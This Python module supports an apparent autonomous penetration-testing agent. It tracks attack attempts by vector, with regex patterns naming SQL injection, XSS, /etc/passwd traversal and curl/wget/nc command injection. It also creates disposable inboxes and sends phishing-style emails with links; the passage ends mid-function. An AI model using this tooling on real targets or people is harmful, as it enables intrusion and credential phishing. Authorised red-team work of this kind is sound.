#!/usr/bin/env python3
"""
apex_ops — supporting subsystems for the APEX agent.

Three things live here, each usable on its own:

  Memory        Durable record of what was tried, what it proved, what died.
                Injected into the prompt every step so the model stops
                re-probing a closed surface and moves to an untried vector.

  TempMail      Disposable inboxes (mail.tm, then guerrillamail, plus a local
                sink for captures the phishing server receives).

  PhishServer   Authorized-simulation capture server + page builder. Records
                submitted fields, never executes them.

Everything persists under the agent workspace so a freeze, a crash or a
restart does not lose the run's state.
"""
from __future__ import annotations

import json
import os
import re
import random
import string
import threading
import time
import hashlib
import html as _html
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, urljoin

import base64
import smtplib
import ssl
from email.message import EmailMessage
from email.utils import formatdate, make_msgid

import requests

TIMEOUT = 25


def _now():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def _atomic_json(path, data):
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=1, ensure_ascii=False)
    os.replace(tmp, path)


# ==========================================================================
# ATTEMPT / VECTOR TAXONOMY
# ==========================================================================
# Classifying the payload is what turns a raw request log into a coverage map:
# "surface X has had sqli and xss, never ssti" is the sentence that makes the
# agent try something new instead of re-firing a closed probe.
VECTOR_PATTERNS = (
    ("sqli", re.compile(r"(\bunion\b\s+(all\s+)?select|\bor\b\s+['\"]?\d+['\"]?\s*=\s*['\"]?\d+|"
                        r"'\s*or\s+'|sleep\s*\(|benchmark\s*\(|information_schema|"
                        r"pg_sleep|waitfor\s+delay|--\s|-{2}\s*$|/\*!?\d*)", re.I)),
    ("xss", re.compile(r"(<script|onerror\s*=|onload\s*=|javascript:|<svg|<img\s+src\s*=\s*x|"
                       r"alert\s*\(|prompt\s*\(|document\.cookie)", re.I)),
    ("ssti", re.compile(r"(\{\{.*?\}\}|\$\{.*?\}|<%=.*?%>|\{%.*?%\})", re.I)),
    ("path-traversal", re.compile(r"(\.\./|\.\.\\|%2e%2e|/etc/passwd|boot\.ini|c:\\\\windows)", re.I)),
    ("ssrf", re.compile(r"(https?://(127\.0\.0\.1|localhost|169\.254\.|\[::1\]|10\.|192\.168\.)"
                        r"|file://|gopher://|dict://|@127\.0\.0\.1)", re.I)),
    ("cmd-injection", re.compile(r"([;|&`]\s*(id|whoami|cat|ls|ping|curl|wget|nc)\b|"
                                 r"\$\(|`[^`]+`)", re.I)),
    ("xxe", re.compile(r"(<!ENTITY|<!DOCTYPE\s+\w+\s*\[|SYSTEM\s+['\"]file:)", re.I)),
    ("nosql", re.compile(r"(\$ne|\$gt|\$regex|\$where|\{\s*\"?\$)", re.I)),
    ("open-redirect", re.compile(r"((url|next|redirect|return|dest|continue)=https?://)", re.I)),
    ("auth-bypass", re.compile(r"(admin'?\s*--|'?\s*or\s+1\s*=\s*1|role=admin|is_admin|"
                               r"authenticated|jwt|bearer\s+null)", re.I)),
    ("idor", re.compile(r"(/(users?|accounts?|orders?|invoices?|admin)/?\d+|"
                        r"[?&](id|uid|user_id|account)=\d+)", re.I)),
    ("crlf-header", re.compile(r"(%0d%0a|\r\n)", re.I)),
)

OUTCOME_CLASSES = ("blocked", "error", "no-change", "reflected", "changed",
                   "auth-granted", "data-exposed", "server-error", "unknown")


def classify_vector(*texts):
    """Best-effort label for what kind of test a call represents."""
    blob = " ".join(str(t) for t in texts if t)
    hits = [name for name, rx in VECTOR_PATTERNS if rx.search(blob)]
    return hits[0] if hits else "generic"


def classify_outcome(status=None, body="", verdict=None):
    """Map a response onto a coarse outcome class the coverage map can reason on."""
    v = (verdict or "").lower()
    b = (body or "").lower()
    if any(k in v for k in ("auth", "login", "session", "privileged")):
        return "auth-granted"
    if any(k in v for k in ("dumped", "extracted", "exposed", "credential")):
        return "data-exposed"
    if any(k in v for k in ("reflected", "echo")):
        return "reflected"
    if any(k in v for k in ("blocked", "denied", "forbidden", "waf")):
        return "blocked"
    if status in (401, 403):
        return "blocked"
    if status and status >= 500:
        return "server-error"
    if any(k in b for k in ("syntax error", "sql error", "unclosed quotation",
                            "you have an error in your sql")):
        return "server-error"
    if status and 200 <= status < 400:
        return "no-change"
    return "unknown"


# ==========================================================================
# MEMORY
# ==========================================================================
class Memory:
    """Durable, compact mission memory.

    The point is coverage, not logging: every attempt is reduced to
    (surface, vector, outcome) so the model can be shown what is CLOSED and
    what is UNTRIED. Dead ends are first-class, because "I tried that and it
    failed" is the single most useful thing to prevent a loop.
    """

    MAX_ATTEMPTS = 400
    MAX_JOURNAL = 60

    def __init__(self, path):
        self.path = path
        self.lock = threading.RLock()
        self.data = self._load()

    # ---------- persistence ----------
    def _blank(self):
        return {"objective": "", "contract": {}, "steps": 0, "status": "idle",
                "attempts": [], "confirmed": [], "dead_ends": [], "hypotheses": [],
                "journal": [], "summary": "", "last_action": "", "updated": "",
                "campaigns": [], "inboxes": []}

    def _load(self):
        try:
            with open(self.path, encoding="utf-8") as f:
                d = json.load(f)
            base = self._blank()
            base.update(d if isinstance(d, dict) else {})
            return base
        except Exception:
            return self._blank()

    def save(self):
        with self.lock:
            self.data["updated"] = _now()
            try:
                _atomic_json(self.path, self.data)
            except Exception:
                pass

    def reset_for(self, objective, contract=None):
        with self.lock:
            keep = {"campaigns": self.data.get("campaigns", []),
                    "inboxes": self.data.get("inboxes", [])}
            self.data = self._blank()
            self.data.update(keep)
            self.data["objective"] = str(objective or "")[:2000]
            self.data["contract"] = contract or {}
            self.data["status"] = "running"
            self.data["started"] = _now()
        self.save()

    # ---------- recording ----------
    def attempt(self, step, surface, vector, payload, outcome, note="", evidence=None):
        """Record one probe. Identical (surface, vector, payload) collapses."""
        with self.lock:
            sig = hashlib.sha256(
                f"{surface}|{vector}|{payload}".encode()).hexdigest()[:12]
            for a in self.data["attempts"]:
                if a.get("sig") == sig:
                    a["tries"] = a.get("tries", 1) + 1
                    a["outcome"] = outcome or a.get("outcome")
                    a["step"] = step
                    self.save()
                    return a
            rec = {"id": len(self.data["attempts"]) + 1, "step": step,
                   "at": _now(), "surface": str(surface)[:220],
                   "vector": vector or "generic", "payload": str(payload)[:300],
                   "outcome": outcome or "unknown", "note": str(note)[:300],
                   "evidence": evidence, "sig": sig, "tries": 1}
            self.data["attempts"].append(rec)
            if len(self.data["attempts"]) > self.MAX_ATTEMPTS:
                self.data["attempts"] = self.data["attempts"][-self.MAX_ATTEMPTS:]
            self.save()
            return rec

    def confirm(self, kind, surface, snippet="", vector="", evidence_id=None):
        with self.lock:
            self.data["confirmed"].append({
                "id": len(self.data["confirmed"]) + 1, "at": _now(),
                "kind": str(kind)[:160], "surface": str(surface)[:220],
                "snippet": str(snippet)[:300], "vector": vector,
                "evidence_id": evidence_id})
            self.save()

    def dead_end(self, surface, vector, why=""):
        with self.lock:
            key = (str(surface)[:220], vector)
            for d in self.data["dead_ends"]:
                if (d.get("surface"), d.get("vector")) == key:
                    d["why"] = str(why)[:240]
                    d["tries"] = d.get("tries", 1) + 1
                    self.save()
                    return d
            rec = {"surface": key[0], "vector": vector, "why": str(why)[:240],
                   "at": _now(), "tries": 1}
            self.data["dead_ends"].append(rec)
            self.save()
            return rec

    def hypothesis(self, text, status="open"):
        with self.lock:
            for h in self.data["hypotheses"]:
                if h.get("text") == text:
                    h["status"] = status
                    self.save()
                    return h
            rec = {"text": str(text)[:400], "status": status, "at": _now()}
            self.data["hypotheses"].append(rec)
            self.save()
            return rec

    def checkpoint(self, steps=None, status=None, summary=None, last_action=None):
        """Called every step: this is what survives a freeze."""
        with self.lock:
            if steps is not None:
                self.data["steps"] = steps
            if status:
                self.data["status"] = status
            if summary:
                self.data["summary"] = str(summary)[:6000]
            if last_action:
                self.data["last_action"] = str(last_action)[:300]
                self.data["journal"].append({"step": steps, "at": _now(),
                                             "action": str(last_action)[:300]})
                if len(self.data["journal"]) > self.MAX_JOURNAL:
                    self.data["journal"] = self.data["journal"][-self.MAX_JOURNAL:]
        self.save()

    # ---------- analysis ----------
    def tried(self):
        """(surface, vector) -> strongest outcome seen."""
        rank = {"data-exposed": 6, "auth-granted": 5, "changed": 4,
                "reflected": 3, "server-error": 2, "no-change": 1,
                "blocked": 1, "error": 0, "unknown": 0}
        out = {}
        for a in self.data["attempts"]:
            k = (a.get("surface", ""), a.get("vector", "generic"))
            if k not in out or rank.get(a.get("outcome"), 0) > rank.get(out[k], 0):
                out[k] = a.get("outcome", "unknown")
        return out

    def coverage(self):
        """Group by surface so the agent can see which vectors are left."""
        cov = {}
        for (surface, vector), outcome in self.tried().items():
            cov.setdefault(surface, {})[vector] = outcome
        return cov

    def untried(self, surfaces, vectors):
        """(surface, vector) pairs never attempted — next moves, not guesses."""
        done = {(s, v) for (s, v) in self.tried()}
        # dead ends count as burned: suggesting them again just wastes steps
        dead = {(e.get("surface", ""), e.get("vector", ""))
                for e in (self.data.get("dead_ends") or [])}
        done_surfaces = {s for (s, _v) in done}
        out = []
        for s in surfaces:
            for v in vectors:
                if (s, v) in done or (s, v) in dead:
                    continue
                # a surface never touched at all is the highest-value target
                out.append((s, v, 0 if s not in done_surfaces else 1))
        out.sort(key=lambda t: t[2])
        return out

    def block(self, surfaces=None, vectors=None, max_attempts=14):
        """Prompt-ready digest. Bounded so it never crowds out the task."""
        d = self.data
        lines = []
        confirmed = d.get("confirmed") or []
        if confirmed:
            lines.append("PROVEN (do not re-prove, build on it):")
            for c in confirmed[-6:]:
                lines.append(f"  + {c['kind']} @ {c['surface'][:90]}"
                             + (f" via {c['vector']}" if c.get("vector") else ""))
        else:
            lines.append("PROVEN: nothing yet — no replay-verified exploit.")

        cov = self.coverage()
        if not surfaces and cov:
            # No harvested URLs yet: fall back to surfaces already attempted so
            # the digest can still name the vectors that are left to try.
            surfaces = list(cov.keys())
        if cov:
            lines.append("COVERAGE (surface → vector: outcome) — CLOSED combos are wasted steps:")
            for surface, vmap in list(cov.items())[-8:]:
                parts = []
                for v, o in vmap.items():
                    mark = {"data-exposed": "!!", "auth-granted": "!!", "changed": "!",
                            "reflected": "~", "server-error": "x",
                            "no-change": "-", "blocked": "B", "error": "x"}.get(o, "?")
                    parts.append(f"{v}{mark}")
                lines.append(f"  {surface[:80]} → {', '.join(parts[:10])}")
            lines.append("  legend: !! exposed/auth · ! changed · ~ reflected · "
                         "x error · - no change · B blocked")

        dead = d.get("dead_ends") or []
        if dead:
            lines.append("DEAD ENDS (do not repeat without a new payload class):")
            for e in dead[-6:]:
                lines.append(f"  - {e['surface'][:70]} × {e['vector']}: {e.get('why','')[:90]}")

        hyps = [h for h in (d.get("hypotheses") or []) if h.get("status") == "open"]
        if hyps:
            lines.append("OPEN HYPOTHESES (test these next):")
            for h in hyps[-5:]:
                lines.append(f"  ? {h['text'][:140]}")

        if surfaces and vectors:
            nxt = self.untried(surfaces, vectors)
            if nxt:
                lines.append("UNTRIED COMBINATIONS (highest value first):")
                for s, v, _p in nxt[:6]:
                    lines.append(f"  → {v} on {s[:84]}")

        atts = d.get("attempts") or []
        if atts:
            lines.append(f"LAST {min(len(atts), max_attempts)} ATTEMPTS:")
            for a in atts[-max_attempts:]:
                lines.append(f"  #{a['id']} {a['vector']:<14} {a.get('outcome','?'):<13} "
                             f"{str(a.get('payload',''))[:60]} -> {a['surface'][:60]}")
        if not lines:
            return ("MISSION MEMORY: empty — nothing tried yet. Your first probe "
                    "should map the surface, not guess payloads.")
        return "MISSION MEMORY (persists across steps, freezes and restarts):\n" + \
            "\n".join(lines)

    def resume_brief(self):
        """What the operator means by 'keep trying': where we stopped and why."""
        d = self.data
        cov = self.coverage()
        lines = ["RESUME BRIEFING — you are continuing a mission that was interrupted.",
                 f"Objective: {d.get('objective','')[:400]}",
                 f"Steps completed before the interruption: {d.get('steps', 0)}",
                 f"Last recorded action: {d.get('last_action','(none)')}"]
        if d.get("summary"):
            lines.append("Summary you already produced (treat as your own prior work):\n"
                         + str(d["summary"])[:2500])
        if cov:
            lines.append("Surfaces already probed: " + "; ".join(
                f"{s[:60]} ({','.join(v)})" for s, v in list(cov.items())[-6:]))
        dead = d.get("dead_ends") or []
        if dead:
            lines.append("Known dead ends: " + "; ".join(
                f"{e['surface'][:50]}×{e['vector']}" for e in dead[-6:]))
        lines.append("Do NOT restart from step one and do NOT repeat the attempts "
                     "listed above. Pick the highest-value untried vector from "
                     "MISSION MEMORY and continue.")
        return "\n".join(lines)


# ==========================================================================
# TEMPORARY MAIL
# ==========================================================================
class TempMail:
    """Disposable inboxes for verification-code and reset-link flows.

    Providers are tried in order and remembered per-account, so a later call
    reuses the same mailbox rather than creating a new one each step:
      mail.tm        real IMAP-less JSON API, JWT auth, works headless
      guerrillamail  no-auth fallback when mail.tm is blocked or rate-limited
      local          the phishing capture server's own sink (offline testing)
    """

    MAILTM = "https://api.mail.tm"
    GUERRILLA = "https://api.guerrillamail.com/ajax.php"

    def __init__(self, path, sink_path=None):
        self.path = path
        self.sink_path = sink_path
        self.lock = threading.RLock()
        self.data = self._load()

    def _blank(self):
        return {"accounts": [], "active": None}

    def _load(self):
        try:
            with open(self.path, encoding="utf-8") as f:
                d = json.load(f)
            base = self._blank()
            base.update(d if isinstance(d, dict) else {})
            return base
        except Exception:
            return self._blank()

    def save(self):
        with self.lock:
            try:
                _atomic_json(self.path, dict(self.data))
            except Exception:
                pass

    # ---------- helpers ----------
    @staticmethod
    def _rand(n=10):
        return "".join(random.choice(string.ascii_lowercase + string.digits)
                       for _ in range(n))

    def _session(self):
        s = requests.Session()
        s.headers.update({"User-Agent": "APEX-Agent/2.0", "Accept": "application/json"})
        return s

    # ---------- providers ----------
    def _mailtm_domains(self, s):
        r = s.get(f"{self.MAILTM}/domains?page=1", timeout=TIMEOUT)
        r.raise_for_status()
        items = r.json()
        if isinstance(items, dict):
            items = items.get("hydra:member", [])
        doms = [d.get("domain") for d in items if d.get("domain")]
        if not doms:
            raise RuntimeError("mail.tm returned no domains")
        return doms

    def create_mailtm(self, label=None):
        s = self._session()
        dom = self._mailtm_domains(s)[0]
        local = (label or "apex") + self._rand(8)
        address = f"{local}@{dom}"
        password = self._rand(16)
        r = s.post(f"{self.MAILTM}/accounts",
                   json={"address": address, "password": password}, timeout=TIMEOUT)
        if r.status_code not in (200, 201):
            raise RuntimeError(f"mail.tm account create failed: {r.status_code} "
                               f"{r.text[:200]}")
        tok = s.post(f"{self.MAILTM}/token",
                     json={"address": address, "password": password}, timeout=TIMEOUT)
        tok.raise_for_status()
        token = tok.json().get("token")
        acct = {"provider": "mail.tm", "address": address, "password": password,
                "token": token, "id": self._rand(8), "created": _now(),
                "seen": []}
        return acct

    def create_guerrilla(self, label=None):
        s = self._session()
        s.headers.update({"User-Agent": "Mozilla/5.0", "Accept": "application/json"})
        r = s.get(self.GUERRILLA, params={"f": "get_email_address", "lang": "en"},
                  timeout=TIMEOUT)
        r.raise_for_status()
        j = r.json()
        acct = {"provider": "guerrillamail", "address": j.get("email_addr"),
                "sid": j.get("sid_token"), "id": self._rand(8), "created": _now(),
                "seen": []}
        return acct

    def create_local(self, label=None):
        addr = f"{(label or 'apex')}-{self._rand(6)}@lab.local"
        return {"provider": "local", "address": addr, "id": self._rand(8),
                "created": _now(), "seen": []}

    def create(self, label=None, provider="auto"):
        """Create a mailbox and make it active. Returns the account record."""
        errors = []
        order = ([provider] if provider in ("mail.tm", "guerrillamail", "local")
                 else ["mail.tm", "guerrillamail", "local"])
        for p in order:
            try:
                if p == "mail.tm":
                    acct = self.create_mailtm(label)
                elif p == "guerrillamail":
                    acct = self.create_guerrilla(label)
                else:
                    acct = self.create_local(label)
                with self.lock:
                    self.data["accounts"].append(acct)
                    self.data["active"] = acct["id"]
                self.save()
                return acct
            except Exception as e:
                errors.append(f"{p}: {type(e).__name__}: {str(e)[:120]}")
        raise RuntimeError("no mail provider available — " + " | ".join(errors))

    def active(self):
        for a in self.data.get("accounts", []):
            if a.get("id") == self.data.get("active"):
                return a
        return None

    def use(self, ident):
        for a in self.data.get("accounts", []):
            if a.get("id") == ident or a.get("address") == ident:
                self.data["active"] = a["id"]
                self.save()
                return a
        raise RuntimeError(f"unknown mailbox: {ident}")

    # ---------- reading ----------
    def _mailtm_token(self, acct):
        if acct.get("token"):
            return acct["token"]
        s = self._session()
        r = s.post(f"{self.MAILTM}/token",
                   json={"address": acct["address"], "password": acct["password"]},
                   timeout=TIMEOUT)
        r.raise_for_status()
        acct["token"] = r.json().get("token")
        self.save()
        return acct["token"]

    def _local_sink(self):
        if not self.sink_path or not os.path.exists(self.sink_path):
            return []
        out = []
        try:
            with open(self.sink_path, encoding="utf-8") as f:
                for line in f:
                    line = line.strip()
                    if line:
                        try:
                            out.append(json.loads(line))
                        except Exception:
                            pass
        except Exception:
            return []
        return out

    def inbox(self, acct=None, limit=10):
        """Return [{id, from, subject, seen, preview}] newest first."""
        acct = acct or self.active()
        if not acct:
            raise RuntimeError("no active mailbox — create one first")
        prov = acct.get("provider")
        msgs = []
        if prov == "mail.tm":
            s = self._session()
            tok = self._mailtm_token(acct)
            s.headers.update({"Authorization": f"Bearer {tok}"})
            r = s.get(f"{self.MAILTM}/messages?page=1", timeout=TIMEOUT)
            if r.status_code == 401:      # token expired: refresh once
                acct["token"] = None
                s.headers["Authorization"] = f"Bearer {self._mailtm_token(acct)}"
                r = s.get(f"{self.MAILTM}/messages?page=1", timeout=TIMEOUT)
            r.raise_for_status()
            items = r.json()
            if isinstance(items, dict):
                items = items.get("hydra:member", [])
            for m in items[:limit]:
                frm = m.get("from") or {}
                msgs.append({"id": m.get("id"),
                             "from": frm.get("address") or frm.get("name") or "?",
                             "subject": m.get("subject") or "",
                             "seen": bool(m.get("seen")),
                             "intro": (m.get("intro") or "")[:200],
                             "date": m.get("createdAt")})
        elif prov == "guerrillamail":
            s = self._session()
            s.headers.update({"User-Agent": "Mozilla/5.0"})
            r = s.get(self.GUERRILLA, params={"f": "get_email_list", "offset": 0,
                                              "sid_token": acct.get("sid")},
                      timeout=TIMEOUT)
            r.raise_for_status()
            for m in (r.json().get("list") or [])[:limit]:
                msgs.append({"id": m.get("mail_id"),
                             "from": m.get("mail_from") or "?",
                             "subject": m.get("mail_subject") or "",
                             "seen": False,
                             "intro": (m.get("mail_excerpt") or "")[:200],
                             "date": m.get("mail_timestamp")})
        else:
            for cap in self._local_sink()[-limit:][::-1]:
                msgs.append({"id": cap.get("capture_id"),
                             "from": cap.get("ip") or "source",
                             "subject": cap.get("subject") or "phish capture",
                             "seen": True,
                             "intro": json.dumps(cap.get("fields") or {})[:200],
                             "date": cap.get("time")})
        return {"address": acct.get("address"), "provider": prov,
                "count": len(msgs), "messages": msgs}


    # ---------- sending ----------
    # Receive-only providers cannot submit mail: mail.tm and Guerrilla Mail have
    # no submission endpoint. Sending therefore needs an operator-supplied
    # transport. Read from the environment at call time so the operator can
    # export credentials without restarting the harness.
    SEND_TRANSPORTS = ("smtp", "resend", "sendgrid", "mailgun")

    @staticmethod
    def _send_config():
        e = os.environ.get
        cfg = {}
        if e("APEX_SMTP_HOST"):
            cfg["smtp"] = {
                "host": e("APEX_SMTP_HOST"),
                "port": int(e("APEX_SMTP_PORT") or 587),
                "user": e("APEX_SMTP_USER") or "",
                "pass": e("APEX_SMTP_PASS") or "",
                "from": e("APEX_SMTP_FROM") or e("APEX_SMTP_USER") or "",
                "tls": (e("APEX_SMTP_TLS") or "starttls").lower(),
            }
        if e("APEX_RESEND_API_KEY"):
            cfg["resend"] = {"key": e("APEX_RESEND_API_KEY"),
                             "from": e("APEX_RESEND_FROM") or ""}
        if e("APEX_SENDGRID_API_KEY"):
            cfg["sendgrid"] = {"key": e("APEX_SENDGRID_API_KEY"),
                               "from": e("APEX_SENDGRID_FROM") or ""}
        if e("APEX_MAILGUN_API_KEY") and e("APEX_MAILGUN_DOMAIN"):
            cfg["mailgun"] = {"key": e("APEX_MAILGUN_API_KEY"),
                              "domain": e("APEX_MAILGUN_DOMAIN"),
                              "from": (e("APEX_MAILGUN_FROM")
                                       or f"APEX <mailgun@{e('APEX_MAILGUN_DOMAIN')}>")}
        return cfg

    @staticmethod
    def _smtp_reachable(host, port, timeout=6):
        import socket as _s
        try:
            sk = _s.create_connection((host, port), timeout=timeout)
            sk.close()
            return True, ""
        except Exception as ex:
            return False, f"{type(ex).__name__}: {str(ex)[:60]}"

    def send_status(self, probe=False):
        """Which send transports are configured, and whether they are reachable.

        `probe=True` opens a TCP connection to each configured endpoint so the
        agent can distinguish "no credentials" from "network blocked" instead of
        guessing.
        """
        cfg = self._send_config()
        out = {}
        for name in self.SEND_TRANSPORTS:
            if name not in cfg:
                out[name] = {"configured": False}
                continue
            c = cfg[name]
            entry = {"configured": True}
            if name == "smtp":
                entry["host"] = c["host"]
                entry["port"] = c["port"]
                entry["from"] = c["from"] or "(unset)"
                entry["tls"] = c["tls"]
                if probe:
                    ok, err = self._smtp_reachable(c["host"], c["port"])
                    entry["reachable"] = ok
                    if err:
                        entry["probe_error"] = err
            else:
                entry["from"] = c["from"] or "(unset)"
                if probe:
                    entry["reachable"] = True   # HTTPS APIs share port 443
            out[name] = entry
        ready = [k for k, v in out.items() if v.get("configured")]
        return {"ok": True, "configured": ready, "transports": out,
                "ready": bool(ready),
                "note": ("a receive-only temp inbox (mail.tm, guerrillamail) "
                         "cannot send; delivery needs one of these transports")
                if not ready else
                ("sending via " + ", ".join(ready))}

    def send(self, to, subject, body="", html=None, link=None,
             transport=None, reply_to=None, from_addr=None, probe=False,
             dry_run=False):
        """Send one message and return what actually happened.

        Never pretends: if nothing is configured the refusal carries the exact
        environment variables to set and an explicit instruction not to improvise
        a sender from the shell.
        """
        to = str(to or "").strip()
        if not to or "@" not in to:
            return {"ok": False, "error": "send needs to=<address>"}
        subject = str(subject or "(no subject)")[:200]
        text = str(body or "")
        if link:
            url = str(link).strip()
            text = (text.rstrip() + ("\n\n" if text.strip() else "") + url)
        if not text.strip() and not html and not dry_run:
            return {"ok": False, "error": "send needs body= or link="}

        cfg = self._send_config()
        order = ([transport] if transport in cfg
                 else ([transport] if transport in self.SEND_TRANSPORTS else [])
                 + [n for n in self.SEND_TRANSPORTS if n in cfg])
        order = [n for n in order if n in cfg]
        if not order:
            return {
                "ok": False,
                "not_configured": True,
                "error": ("no mail sender is configured, so this message was "
                          "NOT sent. Temp inboxes (mail.tm / guerrillamail) are "
                          "receive-only and cannot submit mail, and this host "
                          "has no sendmail."),
                "configure_any_of": {
                    "smtp": ("APEX_SMTP_HOST, APEX_SMTP_PORT (587), "
                             "APEX_SMTP_USER, APEX_SMTP_PASS, "
                             "APEX_SMTP_FROM, APEX_SMTP_TLS=starttls"),
                    "resend": "APEX_RESEND_API_KEY, APEX_RESEND_FROM",
                    "sendgrid": "APEX_SENDGRID_API_KEY, APEX_SENDGRID_FROM",
                    "mailgun": ("APEX_MAILGUN_API_KEY, APEX_MAILGUN_DOMAIN, "
                                "APEX_MAILGUN_FROM"),
                },
                "do_not": ("do not hunt for sendmail, msmtp, Formspree, "
                           "StaticForms or EmailJS, and do not try to relay "
                           "through the recipient domain's MX: an MX record is "
                           "inbound only and will refuse to relay. Outbound SMTP "
                           "and the HTTPS APIs above are reachable from this "
                           "host, so this is a missing-credential problem, not a "
                           "network one. Put the link in your report instead."),
                "unsent": {"to": to, "subject": subject, "link": link or ""},
            }

        errors = []
        for name in order:
            c = cfg[name]
            frm = str(from_addr or c.get("from") or "").strip()
            if not frm:
                errors.append({name: "no from address configured "
                                     "(set APEX_*_FROM)"})
                continue
            try:
                if name == "smtp":
                    mid = self._send_smtp(c, frm, to, subject, text, html,
                                          reply_to, probe, dry_run=dry_run)
                elif dry_run:
                    # Only SMTP has a meaningful auth-only check; an HTTP API
                    # validates the key when it accepts the message, so there is
                    # nothing to verify without sending.
                    errors.append({name: "dry_run is only supported for smtp"})
                    continue
                elif name == "resend":
                    mid = self._send_resend(c, frm, to, subject, text, html,
                                           reply_to)
                elif name == "sendgrid":
                    mid = self._send_sendgrid(c, frm, to, subject, text, html,
                                              reply_to)
                else:
                    mid = self._send_mailgun(c, frm, to, subject, text, html,
                                             reply_to)
                rec = {"to": to, "subject": subject, "transport": name,
                       "from": frm, "at": _now(), "id": mid,
                       "link": link or ""}
                with self.lock:
                    self.data.setdefault("sent", []).append(rec)
                    self.data["sent"] = self.data["sent"][-200:]
                self.save()
                return {"ok": True, "sent": rec,
                        "message_id": mid, "transport": name,
                        "note": "accepted by the transport; delivery is not "
                                "guaranteed until it appears in the inbox"}
            except Exception as e:
                errors.append({name: f"{type(e).__name__}: {str(e)[:220]}"})
        return {"ok": False, "error": "every configured transport failed",
                "attempts": errors,
                "hint": ("for SMTP the from address normally has to match the "
                         "authenticated account; for the HTTP APIs it must be a "
                         "verified sender/domain")}

    def _send_smtp(self, c, frm, to, subject, text, html, reply_to, probe,
                   dry_run=False):
        msg = EmailMessage()
        msg["From"] = frm
        msg["To"] = to
        msg["Subject"] = subject
        msg["Date"] = formatdate(localtime=True)
        msg["Message-ID"] = make_msgid(domain=(frm.split("@")[-1] or None))
        if reply_to:
            msg["Reply-To"] = str(reply_to)
        msg.set_content(text or "(see HTML part)")
        if html:
            msg.add_alternative(str(html), subtype="html")

        ctx = ssl.create_default_context()
        if c["tls"] == "ssl":
            srv = smtplib.SMTP_SSL(c["host"], c["port"], timeout=30, context=ctx)
        else:
            srv = smtplib.SMTP(c["host"], c["port"], timeout=30)
        try:
            srv.ehlo()
            if c["tls"] == "starttls":
                srv.starttls(context=ctx)
                srv.ehlo()
            if c["user"] and c["pass"]:
                try:
                    srv.login(c["user"], c["pass"])
                except smtplib.SMTPAuthenticationError as e:
                    raise RuntimeError(
                        "SMTP credentials rejected (%s): %s -- check "
                        "APEX_SMTP_USER / APEX_SMTP_PASS"
                        % (getattr(e, "smtp_code", "?"),
                           str(getattr(e, "smtp_error", "") or e)[:140]))
                except smtplib.SMTPServerDisconnected:
                    # Gmail and SendGrid both disconnect on a rejected AUTH
                    # rather than returning 535. The socket completed EHLO and
                    # STARTTLS, so this is not a network problem.
                    raise RuntimeError(
                        "SMTP server closed the connection during AUTH. "
                        "Measured on smtp.gmail.com and smtp.sendgrid.net: they "
                        "disconnect on rejected credentials instead of returning "
                        "535. Connection and STARTTLS both succeeded, so this is "
                        "an authentication failure, not a network one. Check "
                        "APEX_SMTP_USER / APEX_SMTP_PASS; for Gmail the password "
                        "must be a 16-character App Password (2FA enabled), not "
                        "the normal account password.")
            if dry_run:
                return "dry-run (authenticated, nothing sent)"
            srv.send_message(msg)
        finally:
            try:
                srv.quit()
            except Exception:
                pass
        return msg["Message-ID"]

    def _send_resend(self, c, frm, to, subject, text, html, reply_to):
        payload = {"from": frm, "to": [to], "subject": subject}
        if text:
            payload["text"] = text
        if html:
            payload["html"] = str(html)
        if reply_to:
            payload["reply_to"] = str(reply_to)
        r = requests.post("https://api.resend.com/emails",
                          headers={"Authorization": f"Bearer {c['key']}",
                                   "Content-Type": "application/json"},
                          json=payload, timeout=TIMEOUT)
        if r.status_code not in (200, 201, 202):
            raise RuntimeError(f"HTTP {r.status_code} {r.text[:180]}")
        return (r.json() or {}).get("id", "resend-ok")

    def _send_sendgrid(self, c, frm, to, subject, text, html, reply_to):
        content = []
        if text:
            content.append({"type": "text/plain", "value": text})
        if html:
            content.append({"type": "text/html", "value": str(html)})
        payload = {"personalizations": [{"to": [{"email": to}]}],
                   "from": {"email": frm},
                   "subject": subject,
                   "content": content or [{"type": "text/plain",
                                           "value": "(empty)"}]}
        if reply_to:
            payload["reply_to"] = {"email": str(reply_to)}
        r = requests.post("https://api.sendgrid.com/v3/mail/send",
                          headers={"Authorization": f"Bearer {c['key']}",
                                   "Content-Type": "application/json"},
                          json=payload, timeout=TIMEOUT)
        if r.status_code not in (200, 201, 202):
            raise RuntimeError(f"HTTP {r.status_code} {r.text[:180]}")
        return r.headers.get("X-Message-Id", "sendgrid-ok")

    def _send_mailgun(self, c, frm, to, subject, text, html, reply_to):
        data = {"from": frm, "to": to, "subject": subject}
        if text:
            data["text"] = text
        if html:
            data["html"] = str(html)
        if reply_to:
            data["h:Reply-To"] = str(reply_to)
        r = requests.post(
            f"https://api.mailgun.net/v3/{c['domain']}/messages",
            auth=("api", c["key"]), data=data, timeout=TIMEOUT)
        if r.status_code not in (200, 202):
            raise RuntimeError(f"HTTP {r.status_code} {r.text[:180]}")
        return (r.json() or {}).get("id", "mailgun-ok")

    def read(self, msg_id, acct=None):
        """Full body of one message, plus any codes/links worth quoting."""
        acct = acct or self.active()
        if not acct:
            raise RuntimeError("no active mailbox")
        prov = acct.get("provider")
        body = ""
        subj = ""
        frm = ""
        if prov == "mail.tm":
            s = self._session()
            s.headers.update({"Authorization": f"Bearer {self._mailtm_token(acct)}"})
            r = s.get(f"{self.MAILTM}/messages/{msg_id}", timeout=TIMEOUT)
            r.raise_for_status()
            j = r.json()
            subj = j.get("subject") or ""
            frm = (j.get("from") or {}).get("address") or ""
            body = " ".join(j.get("text") or []) or ""
            if not body and j.get("html"):
                body = re.sub(r"<[^>]+>", " ", " ".join(j.get("html") or []))
        elif prov == "guerrillamail":
            s = self._session()
            s.headers.update({"User-Agent": "Mozilla/5.0"})
            r = s.get(self.GUERRILLA, params={"f": "fetch_email", "email_id": msg_id,
                                              "sid_token": acct.get("sid")},
                      timeout=TIMEOUT)
            r.raise_for_status()
            j = r.json()
            subj = j.get("mail_subject") or ""
            frm = j.get("mail_from") or ""
            body = re.sub(r"<[^>]+>", " ", j.get("mail_body") or "")
        else:
            for cap in self._local_sink():
                if cap.get("capture_id") == msg_id:
                    body = json.dumps(cap, indent=1)
                    subj = cap.get("subject") or ""
                    break
        codes = re.findall(r"\b(\d{4,8})\b", body)[:6]
